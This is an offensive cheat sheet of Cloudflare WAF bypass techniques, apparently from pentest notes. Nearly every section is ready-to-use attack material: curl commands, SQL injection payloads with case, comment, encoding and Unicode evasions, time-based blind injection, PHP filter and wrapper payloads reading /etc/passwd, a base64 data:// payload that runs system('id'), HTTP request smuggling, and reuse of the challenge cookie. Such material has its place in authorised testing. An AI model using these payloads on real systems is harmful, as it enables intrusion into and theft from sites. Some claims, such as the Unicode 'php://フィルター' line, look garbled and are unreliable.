# Cloudflare WAF Bypass Techniques

## Cloudflare Detection

```bash
# Confirm Cloudflare
curl -sI https://target.com | grep -i "cf-ray\|server: cloudflare\|cf-cache-status"
# → cf-ray: a0d9dcd8a8ad272d-BKK
# → server: cloudflare
```

## Technique 1: Origin IP Direct Access

```bash
# If you found the origin IP (see origin-discovery.md)
curl -s http://<ORIGIN_IP>/path -H "Host: target.com"

# Cloudflare WAF rules DON'T apply when accessing origin directly
# All SQLi/RCE/LFI payloads work without restriction
```

## Technique 2: HTTP Version Downgrade

```bash
# Some Cloudflare rules only inspect HTTP/1.1
# Try HTTP/2 which may bypass inspection
curl -s --http2 https://target.com/path

# Or use nghttp2
nghttp -v https://target.com/path
```

## Technique 3: Chunked Transfer Encoding

```bash
# Send payload in chunks to bypass signature matching
curl -s -X POST https://target.com/path \
  -H "Transfer-Encoding: chunked" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-binary $'5\r\nuser\r\n5\r\n=admin\r\n0\r\n\r\n'
```

## Technique 4: Content-Type Confusion

```bash
# Cloudflare may not inspect non-standard Content-Types
curl -s -X POST https://target.com/path \
  -H "Content-Type: application/json" \
  -d '{"id": "1 UNION SELECT 1,2,3--"}'

# Or multipart/form-data
curl -s -X POST https://target.com/path \
  -F "id=1 UNION SELECT 1,2,3--"
```

## Technique 5: Case Variation

```bash
# Some WAF rules are case-sensitive
# SQL keywords
sElEcT * fRoM users
UnIoN sElEcT 1,2,3--

# PHP wrappers
Php://filter/convert.base64-encode/resource=
PHAR://path/to/file
```

## Technique 6: Comment Injection (SQL)

```bash
# MySQL inline comments
/*!50000 UNION*//*!50000 SELECT*/1,2,3--
/*!50000 AND*/1=1--
UNI/**/ON SEL/**/ECT 1,2,3--

# PostgreSQL
UNION/**/SELECT/**/1,2,3--
```

## Technique 7: URL Encoding Layers

```bash
# Single URL encode
%27%20OR%20%271%27%3D%271

# Double URL encode
%2527%2520OR%2520%25271%2527%253D%25271

# Mixed encoding
' OR %271%27=%271
```

## Technique 8: Unicode Bypass

```bash
# Unicode equivalents
＇ OR ＇1＇=＇1    # Fullwidth quotes
' OR '1'='1       # Unicode apostrophe
\u0027 OR \u00271\u0027=\u00271

# For PHP wrappers
php://filter    → php://フィルター (Unicode chars)
```

## Technique 9: Null Bytes and Special Chars

```bash
# Null byte injection (works on older PHP)
%00' OR '1'='1
/index.php%00.jpg

# Tab and newline
'%09OR%09'1'='1
'%0AOR%0A'1'='1
```

## Technique 10: Parameter Pollution

```bash
# Duplicate parameters
?id=1&id=1 UNION SELECT 1,2,3--
?id=1&id=-1 UNION SELECT 1,2,3--

# HPP via different sources
GET /path?id=1 HTTP/1.1
Host: target.com
X-Forwarded-For: 1 UNION SELECT 1,2,3--
```

## Technique 11: WAF-Specific Rule Gaps

```bash
# Cloudflare often allows:
# - JSON body with SQL in values (not form-urlencoded)
# - Multipart form data with SQL in filename
# - SQL in cookies (not always inspected)
# - SQL in custom headers

# Test with JSON
curl -s -X POST https://target.com/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin\" OR \"1\"=\"1", "password": "test"}'
```

## Technique 12: Time-Based Blind SQLi (WAF Evasion)

```bash
# Instead of SLEEP() which is often blocked:
# MySQL BENCHMARK()
' AND BENCHMARK(10000000,SHA1('test'))--

# PostgreSQL pg_sleep()
'; SELECT pg_sleep(5)--

# Use conditional time delays
' AND IF(1=1, BENCHMARK(10000000,SHA1('test')), 0)--
```

## Technique 13: PHP Wrapper Bypass

```bash
# When php:// and phar:// are blocked:

# Try with different cases
Php://filter/convert.base64-encode/resource=
PHP://filter/convert.base64-encode/resource=

# Try with URL encoding
php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3D

# Try with double encoding
php%253A%252F%252Ffilter%252Fconvert.base64-encode%252Fresource%253D

# Try with null byte
php://filter%00/convert.base64-encode/resource=

# Try with path normalization
php://filter/convert.base64-encode/resource=..\..\..\..\etc\passwd

# Try data:// wrapper instead
data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==
```

## Technique 14: Request Smuggling via Cloudflare

```bash
# If Cloudflare and origin disagree on chunked parsing
POST /path HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 6

0

GET /admin HTTP/1.1
Host: target.com
```

## Technique 15: Cloudflare Challenge Bypass

```bash
# If Cloudflare shows JS challenge page:
# 1. Use a browser to solve the challenge and get cf_clearance cookie
# 2. Use the cookie in curl requests
curl -s https://target.com/path \
  -b "cf_clearance=<COOKIE_VALUE>; __cf_bm=<BM_VALUE>"

# The clearance cookie is valid for a period and bypasses WAF inspection
```

## Validation Checklist

- [ ] Confirmed WAF is blocking (not origin returning 403)
- [ ] Fingerprinted WAF vendor and version
- [ ] Tried origin IP direct access
- [ ] Tried HTTP/2
- [ ] Tried Content-Type confusion (JSON, multipart)
- [ ] Tried encoding variations (URL, double, Unicode)
- [ ] Tried comment injection (SQL)
- [ ] Tried null bytes and special characters
- [ ] Tried parameter pollution
- [ ] Verified bypass with OOB callback (not just no block)
